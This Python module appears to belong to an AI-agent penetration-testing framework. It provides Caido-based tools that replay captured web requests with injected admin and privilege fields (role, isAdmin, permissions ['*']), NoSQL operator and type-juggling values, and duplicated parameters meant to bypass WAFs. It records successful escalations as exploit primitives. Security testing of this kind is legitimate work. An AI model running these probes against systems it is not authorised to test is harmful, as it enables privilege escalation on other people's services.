"""Semantic Business Logic Mutation Operators.

Provides active semantic mutation testing for:
1. Mass Assignment / Property Injection (privilege escalation via hidden model attributes).
2. JSON Schema Tampering & Type Juggling (array-wrapping, null injection, NoSQL operators).
3. HTTP Parameter Pollution (HPP) (query/body duplication and parser precedence testing).
"""

from __future__ import annotations

import json
import logging
from typing import Any
from urllib.parse import parse_qs, urlencode, urlsplit, urlunsplit

from agents import RunContextWrapper, function_tool

from metis.tools.primitives.tools import add_primitive
from metis.tools.proxy import caido_api
from metis.tools.proxy.tools import _call as _caido_call
from metis.tools.proxy.tools import _ctx_client


logger = logging.getLogger(__name__)

_DEFAULT_MASS_ASSIGNMENT_PROBES: dict[str, Any] = {
    "role": "admin",
    "is_admin": True,
    "isAdmin": True,
    "tier": "enterprise",
    "plan": "enterprise",
    "is_verified": True,
    "verified": True,
    "organization_role": "owner",
    "permissions": ["*"],
    "superuser": True,
    "status": "active",
}


def _err(tool_name: str, exc: Exception) -> str:
    logger.exception("%s error: %s", tool_name, exc)
    return json.dumps(
        {"success": False, "error": f"{tool_name} failed: {exc!s}"},
        ensure_ascii=False,
        default=str,
    )


def _build_mutated_body(
    orig_body: str,
    headers: dict[str, str],
    probes: dict[str, Any],
) -> str:
    content_type = headers.get("content-type", "").lower()
    if "application/json" in content_type or orig_body.strip().startswith("{"):
        try:
            parsed = json.loads(orig_body) if orig_body.strip() else {}
            if isinstance(parsed, dict):
                merged = dict(parsed)
                merged.update(probes)
                return json.dumps(merged)
        except json.JSONDecodeError:
            pass

    form_dict = parse_qs(orig_body, keep_blank_values=True)
    for k, v in probes.items():
        form_dict[k] = [str(v)]
    return urlencode(form_dict, doseq=True)


def _detect_reflected_fields(
    base_body: str,
    mut_body: str,
    probes: dict[str, Any],
) -> list[str]:
    reflected: list[str] = []
    for k, v in probes.items():
        str_val = json.dumps(v) if not isinstance(v, str) else v
        if (f'"{k}"' in mut_body or str_val in mut_body) and (
            str_val not in base_body or f'"{k}"' not in base_body
        ):
            reflected.append(k)
    return reflected


def _apply_schema_mutation(
    orig_val: Any,
    mutation_type: str,
    custom_value: str | None,
) -> Any:
    if mutation_type == "array_wrap":
        res = [orig_val] if not isinstance(orig_val, list) else orig_val[0]
    elif mutation_type == "null_injection":
        res = None
    elif mutation_type == "nosql_operator":
        res = {"$ne": "__nonexistent_probe__"}
    elif mutation_type == "type_flip":
        if isinstance(orig_val, bool):
            res = not orig_val
        elif isinstance(orig_val, int):
            res = str(orig_val)
        else:
            res = True
    elif mutation_type == "custom" and custom_value is not None:
        try:
            res = json.loads(custom_value)
        except json.JSONDecodeError:
            res = custom_value
    else:
        res = [orig_val]
    return res


@function_tool(strict_mode=False)
async def test_mass_assignment(
    ctx: RunContextWrapper,
    request_id: str,
    custom_fields: dict[str, Any] | None = None,
    auto_elevate: bool = True,
) -> str:
    """Test state-changing requests (POST/PUT/PATCH) for Mass Assignment privilege escalation.

    Injects privileged model attributes (e.g. ``role: "admin"``, ``isAdmin: true``,
    ``tier: "enterprise"``, ``verified: true``, ``permissions: ["*"]``) into captured JSON or
    form payloads, replays via Caido, and analyzes response diffs to confirm unauthorized
    property modification. Discovered vectors are automatically recorded as exploit primitives.

    Args:
        ctx: Agent run context containing Caido client.
        request_id: Caido request ID (from ``list_requests``) of a state-changing API call.
        custom_fields: Optional dictionary of specific attributes/fields to inject.
        auto_elevate: Whether to inject standard administrative/privilege escalation fields.
    """
    client = await _ctx_client(ctx)
    if client is None:
        return json.dumps({"success": False, "error": "Caido client not available in run context"})

    probes_to_inject = dict(custom_fields or {})
    if auto_elevate:
        for k, v in _DEFAULT_MASS_ASSIGNMENT_PROBES.items():
            if k not in probes_to_inject:
                probes_to_inject[k] = v

    async def _do_test(caido_client: Any) -> dict[str, Any] | None:
        orig = await caido_api.get_request_with_client(caido_client, request_id, part="request")
        if orig is None or orig.request.raw is None:
            return None

        raw_str = orig.request.raw.decode("utf-8", errors="replace")
        components = caido_api.parse_raw_request(raw_str)
        method = components["method"].upper()
        if method not in {"POST", "PUT", "PATCH"}:
            return {
                "success": False,
                "error": f"Mass assignment testing requires POST/PUT/PATCH, got {method}",
            }

        full_url = caido_api.full_url_from_components(orig.request, components, {})
        orig_body = components["body"] or ""
        headers = dict(components["headers"])

        b_conn, b_raw = caido_api.build_raw_request(
            method=method,
            url=full_url,
            headers=headers,
            body=orig_body,
        )
        base_rep = await caido_api.replay_send_raw(caido_client, raw=b_raw, connection=b_conn)
        base_parsed = caido_api.parse_raw_response(base_rep.get("response_raw")) or {}
        base_status = int(base_parsed.get("status_code") or 0)
        base_body = str(base_parsed.get("body") or "")

        mutated_body = _build_mutated_body(orig_body, headers, probes_to_inject)
        m_conn, m_raw = caido_api.build_raw_request(
            method=method,
            url=full_url,
            headers=headers,
            body=mutated_body,
        )
        mut_rep = await caido_api.replay_send_raw(caido_client, raw=m_raw, connection=m_conn)
        mut_parsed = caido_api.parse_raw_response(mut_rep.get("response_raw")) or {}
        mut_status = int(mut_parsed.get("status_code") or 0)
        mut_body = str(mut_parsed.get("body") or "")

        is_accepted = 200 <= mut_status < 300
        reflected_fields = _detect_reflected_fields(base_body, mut_body, probes_to_inject)
        is_vulnerable = is_accepted and bool(reflected_fields)
        verdict = (
            "vulnerable_mass_assignment"
            if is_vulnerable
            else ("accepted_unconfirmed" if is_accepted else "rejected")
        )

        return {
            "success": True,
            "request_id": request_id,
            "method": method,
            "url": full_url,
            "is_vulnerable": is_vulnerable,
            "verdict": verdict,
            "baseline_status": base_status,
            "mutated_status": mut_status,
            "injected_fields": list(probes_to_inject.keys()),
            "reflected_fields": reflected_fields,
            "response_snippet": mut_body[:400],
        }

    try:
        res = await _caido_call(client, _do_test)
    except Exception as exc:  # noqa: BLE001
        return _err("test_mass_assignment", exc)

    if res is None:
        return json.dumps(
            {"success": False, "error": f"Request {request_id} not found"},
            ensure_ascii=False,
            default=str,
        )

    if res.get("is_vulnerable"):
        for field in res.get("reflected_fields") or []:
            try:
                add_primitive(
                    primitive_type="mass_assignment_field",
                    value=field,
                    source_surface=f"{res.get('method')} {res.get('url')}",
                    description=f"Mass assignment accepted elevated field '{field}'",
                )
            except Exception:
                logger.exception("Failed to record mass assignment primitive")

    return json.dumps(res, ensure_ascii=False, default=str)


@function_tool(strict_mode=False)
async def test_json_schema_tampering(
    ctx: RunContextWrapper,
    request_id: str,
    target_parameter: str,
    mutation_type: str = "array_wrap",
    custom_value: str | None = None,
) -> str:
    """Test API endpoint resilience against JSON schema mutation and type juggling.

    Mutates a target parameter inside a captured JSON request body to detect
    type-confusion, schema bypass, or NoSQL operator evaluation.

    Args:
        ctx: Agent run context containing Caido client.
        request_id: Caido request ID of target API call.
        target_parameter: Key in JSON body to mutate (e.g. ``id``, ``role``, ``status``).
        mutation_type: Mutation strategy:
            - ``array_wrap``: wraps value in list (``"id": [123]``)
            - ``type_flip``: toggles boolean or numeric type
            - ``null_injection``: replaces value with null
            - ``nosql_operator``: replaces value with ``{"$gt": ""}`` or ``{"$ne": ""}``
            - ``custom``: uses custom_value string
        custom_value: Raw JSON string value when ``mutation_type="custom"``.
    """
    client = await _ctx_client(ctx)
    if client is None:
        return json.dumps({"success": False, "error": "Caido client not available in run context"})

    async def _do_tamper(caido_client: Any) -> dict[str, Any] | None:
        orig = await caido_api.get_request_with_client(caido_client, request_id, part="request")
        if orig is None or orig.request.raw is None:
            return None

        raw_str = orig.request.raw.decode("utf-8", errors="replace")
        components = caido_api.parse_raw_request(raw_str)
        orig_body = components["body"] or ""
        try:
            parsed_json = json.loads(orig_body)
            if not isinstance(parsed_json, dict):
                return {"success": False, "error": "Request body is not a top-level JSON object"}
        except (json.JSONDecodeError, TypeError):
            return {"success": False, "error": "Request body does not contain valid JSON"}

        if target_parameter not in parsed_json:
            return {
                "success": False,
                "error": f"Parameter '{target_parameter}' not found in JSON body",
                "available_keys": list(parsed_json.keys()),
            }

        orig_val = parsed_json[target_parameter]
        mutated_val = _apply_schema_mutation(orig_val, mutation_type, custom_value)

        tampered_json = dict(parsed_json)
        tampered_json[target_parameter] = mutated_val
        tampered_body = json.dumps(tampered_json)

        full_url = caido_api.full_url_from_components(orig.request, components, {})
        conn, raw_bytes = caido_api.build_raw_request(
            method=components["method"],
            url=full_url,
            headers=components["headers"],
            body=tampered_body,
        )
        replay_res = await caido_api.replay_send_raw(caido_client, raw=raw_bytes, connection=conn)
        parsed_resp = caido_api.parse_raw_response(replay_res.get("response_raw")) or {}
        resp_status = int(parsed_resp.get("status_code") or 0)
        resp_body = str(parsed_resp.get("body") or "")

        return {
            "success": True,
            "request_id": request_id,
            "target_parameter": target_parameter,
            "mutation_type": mutation_type,
            "original_value": orig_val,
            "mutated_value": mutated_val,
            "response_status": resp_status,
            "is_accepted": 200 <= resp_status < 300,
            "response_snippet": resp_body[:400],
        }

    try:
        res = await _caido_call(client, _do_tamper)
    except Exception as exc:  # noqa: BLE001
        return _err("test_json_schema_tampering", exc)

    if res is None:
        return json.dumps(
            {"success": False, "error": f"Request {request_id} not found"},
            ensure_ascii=False,
            default=str,
        )
    return json.dumps(res, ensure_ascii=False, default=str)


@function_tool(strict_mode=False)
async def test_http_parameter_pollution(
    ctx: RunContextWrapper,
    request_id: str,
    parameter_name: str,
    polluted_value: str,
    mode: str = "duplicate_query",
) -> str:
    """Test parameter precedence and WAF bypass via HTTP Parameter Pollution (HPP).

    Duplicates parameters across query strings or body to identify backend
    precedence differentials (first vs last) that bypass input validation.

    Args:
        ctx: Agent run context containing Caido client.
        request_id: Caido request ID.
        parameter_name: Name of query or body parameter to duplicate.
        polluted_value: Second value injected to test parser precedence.
        mode: Pollution technique:
            - ``duplicate_query``: ``?param=val1&param=val2``
            - ``query_and_body``: injects into query while keeping body intact
    """
    client = await _ctx_client(ctx)
    if client is None:
        return json.dumps({"success": False, "error": "Caido client not available in run context"})

    async def _do_hpp(caido_client: Any) -> dict[str, Any] | None:
        orig = await caido_api.get_request_with_client(caido_client, request_id, part="request")
        if orig is None or orig.request.raw is None:
            return None

        raw_str = orig.request.raw.decode("utf-8", errors="replace")
        components = caido_api.parse_raw_request(raw_str)
        full_url = caido_api.full_url_from_components(orig.request, components, {})
        parsed = urlsplit(full_url)

        mod_query = parsed.query
        if mode == "duplicate_query":
            sep = "&" if mod_query else ""
            mod_query = f"{mod_query}{sep}{parameter_name}={polluted_value}"

        polluted_url = urlunsplit(
            (parsed.scheme, parsed.netloc, parsed.path, mod_query, parsed.fragment)
        )
        conn, raw_bytes = caido_api.build_raw_request(
            method=components["method"],
            url=polluted_url,
            headers=components["headers"],
            body=components["body"],
        )
        rep = await caido_api.replay_send_raw(caido_client, raw=raw_bytes, connection=conn)
        parsed_resp = caido_api.parse_raw_response(rep.get("response_raw")) or {}

        return {
            "success": True,
            "request_id": request_id,
            "parameter_name": parameter_name,
            "polluted_value": polluted_value,
            "mode": mode,
            "response_status": int(parsed_resp.get("status_code") or 0),
            "response_length": int(parsed_resp.get("length") or 0),
            "response_snippet": str(parsed_resp.get("body") or "")[:300],
        }

    try:
        res = await _caido_call(client, _do_hpp)
    except Exception as exc:  # noqa: BLE001
        return _err("test_http_parameter_pollution", exc)

    if res is None:
        return json.dumps(
            {"success": False, "error": f"Request {request_id} not found"},
            ensure_ascii=False,
            default=str,
        )
    return json.dumps(res, ensure_ascii=False, default=str)
